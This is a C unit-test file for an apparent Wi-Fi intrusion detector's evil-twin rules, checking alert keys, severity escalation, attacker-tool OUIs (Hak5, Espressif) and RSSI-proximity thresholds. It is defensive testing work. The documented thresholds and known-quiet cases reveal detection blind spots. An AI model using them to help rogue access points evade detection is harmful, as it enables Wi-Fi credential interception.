    add_beacon(&s, "CorpWiFi", strong,  "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(s.alerts[idx].confidence, TWIN_CONF_MAX);
}

/* ── #89: canonical pair key ────────────────────────────────── */

/* (A,B) and (B,A) are one key — the BSSIDs are ordered before the key
 * is built, so which AP sloth heard first cannot split one finding into
 * two incidents. */
static void test_alert_pair_key_is_order_independent(void) {
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    char k1[ALERT_KEY_LEN], k2[ALERT_KEY_LEN];
    alert_pair_key(k1, sizeof(k1), "twin-fp", a, b, TWIN_SITE_UNSET, "WPA2/WPA2");
    alert_pair_key(k2, sizeof(k2), "twin-fp", b, a, TWIN_SITE_UNSET, "WPA2/WPA2");
    ASSERT_STR(k1, k2);
    /* Lower BSSID first, regardless of argument order. */
    ASSERT_STR(k1, "twin-fp:11:22:33:44:55:66:a8:bb:cc:01:02:03::WPA2/WPA2");
}

/* Rule id, site and security profile are all part of the identity: the
 * same BSSID pair under a different rule or a different security
 * profile is a different finding. `site` stays empty in slice 1 — there
 * is no inventory yet and it is never derived from observed RF. */
static void test_alert_pair_key_separates_rule_site_and_profile(void) {
    uint8_t a[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    uint8_t b[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    char base[ALERT_KEY_LEN], other_rule[ALERT_KEY_LEN];
    char other_site[ALERT_KEY_LEN], other_prof[ALERT_KEY_LEN];
    alert_pair_key(base,       sizeof(base),       "twin",    a, b, TWIN_SITE_UNSET, "OPEN/WPA2");
    alert_pair_key(other_rule, sizeof(other_rule), "twin-fp", a, b, TWIN_SITE_UNSET, "OPEN/WPA2");
    alert_pair_key(other_site, sizeof(other_site), "twin",    a, b, "hq-3f",         "OPEN/WPA2");
    alert_pair_key(other_prof, sizeof(other_prof), "twin",    a, b, TWIN_SITE_UNSET, "WPA2/WPA2");
    ASSERT(strcmp(base, other_rule) != 0);
    ASSERT(strcmp(base, other_site) != 0);
    ASSERT(strcmp(base, other_prof) != 0);
    /* Empty site renders as an empty field, not as a substitute value. */
    ASSERT(strstr(base, "::OPEN/WPA2") != NULL);
}

/* Two candidate pairs under ONE SSID must both survive — the issue's
 * last regression case. Before #89 the same-security branch keyed on
 * `twin-fp:<ssid>`, so the second pair found under a name overwrote the
 * first one's detail in the same engine slot and the operator saw one
 * finding where there were two. */
static void test_evil_twin_two_same_security_pairs_one_ssid_both_survive(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t v1[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t v2[6] = {0x11,0x22,0x33,0x00,0x00,0x01};
    uint8_t v3[6] = {0x99,0x88,0x77,0x00,0x00,0x01};
    add_beacon(&s, "CorpWiFi", v1, "WPA2");
    add_beacon(&s, "CorpWiFi", v2, "WPA2");
    add_beacon(&s, "CorpWiFi", v3, "WPA2");
    alerts_update(&s);
    int twins = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_EVIL_TWIN) twins++;
    ASSERT_GT(twins, 1);
    /* Distinct incidents, not one slot rewritten. */
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        for (int m = k + 1; m < s.alert_count; m++) {
            if (s.alerts[m].type != ALERT_TYPE_EVIL_TWIN) continue;
            ASSERT(strcmp(s.alerts[k].key, s.alerts[m].key) != 0);
        }
    }
}

/* Same for the weak/strong CRIT branch, which keyed on `twin:<ssid>`:
 * two separate OPEN clones of one protected SSID are two findings. */
static void test_evil_twin_two_weak_clones_one_ssid_both_survive(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t good[6]  = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t rogue1[6] = {0x11,0x22,0x33,0x00,0x00,0x01};
    uint8_t rogue2[6] = {0x99,0x88,0x77,0x00,0x00,0x01};
    add_beacon(&s, "CorpWiFi", good,   "WPA2");
    add_beacon(&s, "CorpWiFi", rogue1, "OPEN");
    add_beacon(&s, "CorpWiFi", rogue2, "OPEN");
    alerts_update(&s);
    int crits = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_EVIL_TWIN &&
            s.alerts[k].sev  == ALERT_SEV_CRIT) crits++;
    ASSERT_EQ(crits, 2);
}

/* The pair key the rule actually emits is the canonical one. */
static void test_evil_twin_rule_emits_canonical_pair_key(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    /* Insert the higher BSSID first — the key must not depend on it. */
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    char want[ALERT_KEY_LEN];
    alert_pair_key(want, sizeof(want), "twin-fp", a, b,
                   TWIN_SITE_UNSET, "WPA2/WPA2");
    ASSERT_STR(s.alerts[idx].key, want);
}

/* The scorer is reachable and reports its inputs — the Twins view reads
 * the same function, so the view and the alert cannot drift. */
static void test_twin_evidence_score_exposes_signals(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    add_neighbor(&s, a, b);
    s.beacon_aps[0].fp.vendor_ies_hash = 0x1111u;
    s.beacon_aps[1].fp.vendor_ies_hash = 0x2222u;

    twin_evidence_t ev;
    int cand = twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                   time(NULL), &ev);
    ASSERT_EQ(cand, 1);
    ASSERT_EQ(ev.diff_oui,      1);
    ASSERT_EQ(ev.same_oui,      0);
    ASSERT_EQ(ev.hashes_differ, 1);
    ASSERT_EQ(ev.attacker_oui,  0);
    ASSERT_EQ(ev.nbr_claim,     1);
    ASSERT_EQ(ev.hard,          0);
    ASSERT_EQ(ev.positive, TWIN_W_DIFF_OUI + TWIN_W_IE_HASH);
    ASSERT_EQ(ev.context,  TWIN_C_NBR_CLAIM);
    ASSERT_EQ(ev.confidence,
              TWIN_W_DIFF_OUI + TWIN_W_IE_HASH - TWIN_C_NBR_CLAIM);

    /* No positive evidence -> not a candidate, and the struct still
     * reports what was seen rather than being left undefined. */
    alerts_clear();
    sloth_state_t t; seed_state(&t);
    uint8_t p[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t q[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x02};
    add_beacon(&t, "Office", p, "WPA2");
    add_beacon(&t, "Office", q, "WPA2");
    twin_evidence_t ev2;
    ASSERT_EQ(twin_evidence_score(&t, &t.beacon_aps[0], &t.beacon_aps[1],
                                  time(NULL), &ev2), 0);
    ASSERT_EQ(ev2.same_oui, 1);
    ASSERT_EQ(ev2.positive, 0);

    /* NULL-safe. */
    ASSERT_EQ(twin_evidence_score(&t, NULL, &t.beacon_aps[1],
                                  time(NULL), &ev2), 0);
    ASSERT_EQ(twin_evidence_score(&t, &t.beacon_aps[0], NULL,
                                  time(NULL), NULL), 0);
}

/* Deterministic pair ordering, shared with the Twins view and the
 * `twin_episodes` primary key. */
static void test_twin_pair_order_is_deterministic(void) {
    sloth_state_t s; seed_state(&s);
    uint8_t hi[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t lo[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "N", hi, "WPA2");
    add_beacon(&s, "N", lo, "WPA2");
    const beacon_ap_t *l = NULL, *h = NULL;
    twin_pair_order(&s.beacon_aps[0], &s.beacon_aps[1], &l, &h);
    ASSERT(memcmp(l->bssid, lo, 6) == 0);
    ASSERT(memcmp(h->bssid, hi, 6) == 0);
    /* Reversed arguments, same answer. */
    twin_pair_order(&s.beacon_aps[1], &s.beacon_aps[0], &l, &h);
    ASSERT(memcmp(l->bssid, lo, 6) == 0);
    ASSERT(memcmp(h->bssid, hi, 6) == 0);
}

/* Same SSID + DIFFERENT ciphers (WPA2 vs WPA3) + different OUI — does
 * NOT fire either branch. Cipher mismatch alone isn't enough (neither
 * side is OPEN/WEP), and the WARN branch requires same cipher.
 * Documents a known-quiet edge case. */
static void test_evil_twin_diff_cipher_same_ssid_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0x11,0x22,0x33,0x00,0x00,0x02};
    add_beacon(&s, "Mixed", a, "WPA2");
    add_beacon(&s, "Mixed", b, "WPA3");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
}

/* OPEN networks routinely show same-SSID-different-OUI siblings
 * (airports, multi-vendor hotspots). The WARN branch deliberately
 * skips OPEN to avoid false positives — there's no shared secret to
 * defend. */
static void test_evil_twin_same_open_diff_oui_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0x11,0x22,0x33,0x00,0x00,0x02};
    add_beacon(&s, "Airport-Wifi", a, "OPEN");
    add_beacon(&s, "Airport-Wifi", b, "OPEN");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
}

/* Existing CRIT path must still win when an OPEN AP sits next to a
 * WPA2 sibling with a different OUI — single alert fires, severity is
 * CRIT (not WARN). The two dedup keys ("twin:" vs "twin-fp:") differ,
 * but the cipher-mismatch precludes the WARN branch (same-enc check
 * fails), so only the CRIT key is present. */
static void test_evil_twin_open_plus_wpa2_diff_oui_still_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0x11,0x22,0x33,0x00,0x00,0x02};
    add_beacon(&s, "Cafe-Free", a, "OPEN");
    add_beacon(&s, "Cafe-Free", b, "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    /* Search whole engine to confirm no WARN twin-fp alert sneaked in. */
    int seen_warn = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_EVIL_TWIN &&
            s.alerts[k].sev == ALERT_SEV_WARN) seen_warn = 1;
    }
    ASSERT_EQ(seen_warn, 0);
}

/* WARN alert is symmetric — the same dedup key fires whether the
 * lower-indexed AP is BSSID A or BSSID B. (The inner loop starts at
 * i+1 specifically so we only emit one alert per pair.) */
static void test_evil_twin_same_cipher_diff_oui_pair_dedups(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Insert B before A this time; key must still be "twin-fp:<ssid>". */
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_EVIL_TWIN) count++;
    }
    ASSERT_EQ(count, 1);
}

/* ── Evil-twin Phase 2: vendor-IE hash + attacker OUI escalation ─ */

/* Same-cipher diff-OUI WITH differing vendor-IE hashes → CRIT
 * (firmware mismatch — strong signal of an attacker mirroring SSID
 * but built on different silicon). */
static void test_evil_twin_vendor_hash_mismatch_escalates_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    s.beacon_aps[0].fp.vendor_ies_hash = 0xdeadbeefu;
    s.beacon_aps[1].fp.vendor_ies_hash = 0xcafef00du;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "vendor-IE") != NULL);
}

/* Same-cipher diff-OUI with MATCHING vendor-IE hashes → stays WARN
 * (an unusual but not damning pairing — same firmware running on
 * two different vendor OUIs, e.g. white-label silicon). */
static void test_evil_twin_vendor_hash_match_stays_warn(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    s.beacon_aps[0].fp.vendor_ies_hash = 0xfeedfaceu;
    s.beacon_aps[1].fp.vendor_ies_hash = 0xfeedfaceu;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* One side hash zero (no vendor IE observed yet) → don't escalate.
 * Defends against false CRITs when one beacon is data-poor. */
static void test_evil_twin_vendor_hash_zero_no_escalate(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", a, "WPA2");
    add_beacon(&s, "Cafe-Net", b, "WPA2");
    s.beacon_aps[0].fp.vendor_ies_hash = 0xdeadbeefu;
    s.beacon_aps[1].fp.vendor_ies_hash = 0u;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* Hak5 OUI on one side bumps WARN → CRIT even when vendor hashes
 * agree (or are absent). The Pineapple OUI alone is strong enough. */
static void test_evil_twin_hak5_oui_escalates_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t hak5[6]  = {0x00,0x13,0x37,0x44,0x55,0x66};  /* Hak5 OUI */
    add_beacon(&s, "Cafe-Net", legit, "WPA2");
    add_beacon(&s, "Cafe-Net", hak5,  "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "attacker-tool OUI") != NULL);
}

/* Espressif OUI on one side bumps WARN → CRIT — same logic as Hak5
 * but covers ESP32-Marauder / Wi-Fi-Nugget style rogue APs. */
static void test_evil_twin_espressif_oui_escalates_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t esp[6]   = {0x24,0x0a,0xc4,0x44,0x55,0x66};  /* Espressif OUI */
    add_beacon(&s, "Cafe-Net", legit, "WPA2");
    add_beacon(&s, "Cafe-Net", esp,   "WPA2");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

/* Vendor hashes match AND no attacker OUI present → still WARN,
 * even though OUIs differ. Confirms the WARN tier still exists; the
 * escalation paths are additive, not the default. */
static void test_evil_twin_diff_oui_no_signals_stays_warn(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Neither OUI is in any attacker table; both hashes match. */
    uint8_t a[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t b[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Mesh", a, "WPA2");
    add_beacon(&s, "Mesh", b, "WPA2");
    s.beacon_aps[0].fp.vendor_ies_hash = 0x12345678u;
    s.beacon_aps[1].fp.vendor_ies_hash = 0x12345678u;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* ── Evil-twin Phase 3: RSSI-step proximity ───────────────────
 *
 * Since #189 the swing is reported only for a BSSID that has a twin
 * candidate, so the threshold tests below seed a pair: a second
 * transmitter under the same name with a different globally
 * administered OUI, which rule_evil_twin reports at WARN. */

static const uint8_t PROX_REAL[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
static const uint8_t PROX_ROGUE[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};

/* Index 0 is the original, index 1 the candidate copy. */
static void prox_pair(sloth_state_t *s, const char *ssid) {
    add_beacon(s, ssid, PROX_REAL,  "WPA2");
    add_beacon(s, ssid, PROX_ROGUE, "WPA2");
}

static int prox_count(const sloth_state_t *s) {
    int n = 0;
    for (int k = 0; k < s->alert_count; k++)
        if (s->alerts[k].type == ALERT_TYPE_EVIL_TWIN_PROXIMITY) n++;
    return n;
}

/* 15 dBm delta fires WARN — boundary of the threshold. */
static void test_evil_twin_proximity_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Roving");
    s.beacon_aps[1].rssi_min_60s = -80;
    s.beacon_aps[1].rssi_max_60s = -65;   /* swing = 15 */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "3c:52:a1:01:02:03") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "15 dBm") != NULL);
    ASSERT(strstr(s.alerts[idx].key, "twin-prox:3c:52:a1:01:02:03") != NULL);
    /* The corroborated row is there to be read beside it. */
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN) >= 0);
}

/* 14 dBm delta — one below threshold — no fire. */
static void test_evil_twin_proximity_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Stable");
    s.beacon_aps[1].rssi_min_60s = -79;
    s.beacon_aps[1].rssi_max_60s = -65;   /* swing = 14 */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
}

/* Big swing visible (-50 → -85, 35 dBm) — still WARN, just a larger
 * delta echoed in the detail. */
static void test_evil_twin_proximity_large_swing_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Pineapple-Mimic");
    s.beacon_aps[1].rssi_min_60s = -85;
    s.beacon_aps[1].rssi_max_60s = -50;   /* swing = 35 */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "35 dBm") != NULL);
}

/* rssi_min_60s == 0 means "ring not yet populated" — no fire even if
 * rssi_max_60s would imply a huge delta. Defends against false alerts
 * on initial observation. */
static void test_evil_twin_proximity_unseen_min_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Bootstrap");
    s.beacon_aps[1].rssi_min_60s = 0;      /* sentinel: unseen */
    s.beacon_aps[1].rssi_max_60s = -50;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
}

/* Same as above but max is the sentinel — symmetric guard. */
static void test_evil_twin_proximity_unseen_max_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Bootstrap");
    s.beacon_aps[1].rssi_min_60s = -90;
    s.beacon_aps[1].rssi_max_60s = 0;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
}

/* Per-BSSID dedup — both halves of a pair swinging produce two alerts,
 * one key each. Either half qualifies: an unattributed pair has no
 * accused side to prefer. */
static void test_evil_twin_proximity_per_bssid(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "A");
    s.beacon_aps[0].rssi_min_60s = -80; s.beacon_aps[0].rssi_max_60s = -60;
    s.beacon_aps[1].rssi_min_60s = -85; s.beacon_aps[1].rssi_max_60s = -60;
    alerts_update(&s);
    ASSERT_EQ(prox_count(&s), 2);
}

/* #189, the headline: 254 of the 300 BSSIDs that fired on a field
 * sensor had no twin. A lone BSSID with a 30 dBm swing is a path that
 * changed, and says nothing about impersonation.
 *
 * Three shapes of "no twin": nothing else in the table, another network
 * entirely, and the same network's own second BSSID with no evidence
 * against it (same globally administered OUI, nothing else), which is
 * what a legitimate multi-AP deployment looks like.
 *
 * Mutation (2026-11-11): with the twin_has_candidate() check removed
 * from rule_evil_twin_proximity all three assertions went red. */
static void test_evil_twin_proximity_lone_bssid_no_fire(void) {
    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "Printer", PROX_ROGUE, "WPA2");
    s.beacon_aps[0].rssi_min_60s = -80;
    s.beacon_aps[0].rssi_max_60s = -50;   /* swing = 30 */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    add_beacon(&s, "SomeoneElse", PROX_REAL, "WPA2");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    uint8_t ap1[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    uint8_t ap2[6] = {0x3c,0x52,0xa1,0x0a,0x0b,0x0c};
    add_beacon(&t, "Office", ap1, "WPA2");
    add_beacon(&t, "Office", ap2, "WPA2");
    t.beacon_aps[0].rssi_min_60s = -80;
    t.beacon_aps[0].rssi_max_60s = -50;
    alerts_update(&t);
    ASSERT_EQ(find_alert(&t, ALERT_TYPE_EVIL_TWIN), -1);
    ASSERT_EQ(find_alert(&t, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
}

/* The other branch of the pair definition: an OPEN copy beside a
 * protected original is a candidate too, from either side. */
static void test_evil_twin_proximity_fires_on_a_weak_strong_pair(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", PROX_REAL,  "WPA2");
    add_beacon(&s, "CorpWiFi", PROX_ROGUE, "OPEN");
    s.beacon_aps[1].rssi_min_60s = -80;
    s.beacon_aps[1].rssi_max_60s = -50;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].key, "twin-prox:3c:52:a1:01:02:03") != NULL);
}

/* One device's 2.4 and 5 GHz radios are not a twin pair (#188), so
 * neither radio has a candidate and a swing on one is not reported.
 * The steer from an unrelated address is what would make them a pair
 * if the sibling test were absent; without it the U/L and band rules
 * already leave this pair evidence-free and the test would prove
 * nothing about siblings.
 *
 * Mutation (2026-11-11): twin_pair_is_sibling() returning 0; the
 * assertion below went red. The control after it moves the second
 * radio's first sighting a minute later, where it is a pair again. */
static void test_evil_twin_proximity_sibling_radio_is_no_candidate(void) {
    time_t t0 = time(NULL) - 900;
    uint8_t r24[6]  = {0x28,0x25,0x5f,0x10,0x20,0x14};
    uint8_t r5[6]   = {0x28,0x25,0x5f,0x10,0x20,0x1c};
    uint8_t mesh[6] = {0x64,0x67,0x72,0x01,0x02,0x03};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeNet", r24, "WPA2");
    add_beacon(&s, "HomeNet", r5,  "WPA2");
    s.beacon_aps[0].channel = 6;   s.beacon_aps[0].first_seen = t0;
    s.beacon_aps[1].channel = 157; s.beacon_aps[1].first_seen = t0 + 2;
    s.beacon_aps[1].rssi_min_60s = -80;
    s.beacon_aps[1].rssi_max_60s = -50;
    btm_steer_t *st = &s.btm_steers[s.btm_steer_count++];
    memset(st, 0, sizeof(*st));
    memcpy(st->bssid, mesh, 6);
    st->req_count = 1;
    st->imminent_count = 3;
    memcpy(st->candidates[0], r5, 6);
    st->candidate_count = 1;
    st->first_seen = st->last_seen = time(NULL);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    s.beacon_aps[1].first_seen = t0 + 60;
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);
}

/* A swing anchored at the noise floor. -100 → -80 is the typical lone
 * row of the issue: an AP at the edge of earshot whose weakest beacon
 * happened to decode, not a transmitter that came 20 dB closer. On a
 * real twin pair it is still not reported.
 *
 * Mutation (2026-11-11): the TWIN_PROX_FLOOR_DBM check removed; the
 * first two assertions went red. The third is the boundary from the
 * other side: one dBm above the floor fires. */
static void test_evil_twin_proximity_noise_floor_swing_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Edge");
    s.beacon_aps[1].rssi_min_60s = -100;
    s.beacon_aps[1].rssi_max_60s = -80;   /* swing = 20 */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    s.beacon_aps[1].rssi_min_60s = -92;   /* at the floor: still out */
    s.beacon_aps[1].rssi_max_60s = -60;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    s.beacon_aps[1].rssi_min_60s = -91;
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);
}

/* One positioned fix in the per-poll GNSS history, hand-built: the ring
 * the GNSS rules read through s->gnss_hist. */
static void prox_gnss_fix(gnss_hist_t *h, time_t ts, int has_speed,
                          double speed_mps) {
    memset(h, 0, sizeof(*h));
    h->fixes[0].ts        = ts;
    h->fixes[0].mode      = 3;
    h->fixes[0].has_speed = has_speed;
    h->fixes[0].speed     = speed_mps;
    h->fix_n    = 1;
    h->fix_head = 1;
}

/* A sensor that is itself moving swings every AP it passes, twin or
 * not, so a swing measured while it moved corroborates nothing. Read
 * from the fix history over the same 60 s the RSSI window covers.
 *
 * Mutation (2026-11-11): the twin_sensor_moving() check removed; the
 * first assertion went red. The three after it are the cases that must
 * NOT suppress: a parked sensor's jitter, a drive that ended before the
 * window began, and a fix that carries no speed at all. */
static void test_evil_twin_proximity_quiet_while_the_sensor_moves(void) {
    time_t now = time(NULL);
    static gnss_hist_t h;

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Roadside");
    s.beacon_aps[1].rssi_min_60s = -80;
    s.beacon_aps[1].rssi_max_60s = -50;
    prox_gnss_fix(&h, now - 5, 1, 12.0);          /* about 43 km/h */
    s.gnss_hist = &h;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
    /* The pair itself is not withheld: only its corroborator is. */
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN) >= 0);

    alerts_clear();
    prox_gnss_fix(&h, now - 5, 1, 0.3);           /* parked, jitter */
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);

    alerts_clear();
    prox_gnss_fix(&h, now - 300, 1, 12.0);        /* stopped long ago */
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);

    alerts_clear();
    prox_gnss_fix(&h, now - 5, 0, 12.0);          /* no speed reported */
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);
}

/* The edges of "the sensor moved during the window". The test above
 * uses 12 m/s and 0.3 m/s, 5 s and 300 s, and one fix in the ring, so a
 * threshold of 10 m/s, a 200 s window and a walk that read only the
 * oldest fix all passed it.
 *
 * Mutations (2026-11-11), each red here only: `speed <
 * TWIN_PROX_MOVING_MPS` made `<=` and the constant raised to 10 (the
 * 1.0 m/s row); the age bound raised from RSSI_WIN_SECS to 200 (the
 * 62 s row); the `ts > now` test dropped (the future fix); the ring
 * walk cut to its oldest entry (the three-fix ring).
 *
 * The ages are 58 and 62, not 60 and 61: the rule reads the clock
 * after this function does, and a second may pass between the two. */
static void test_evil_twin_proximity_moving_boundaries(void) {
    time_t now = time(NULL);
    static gnss_hist_t h;

    alerts_clear();
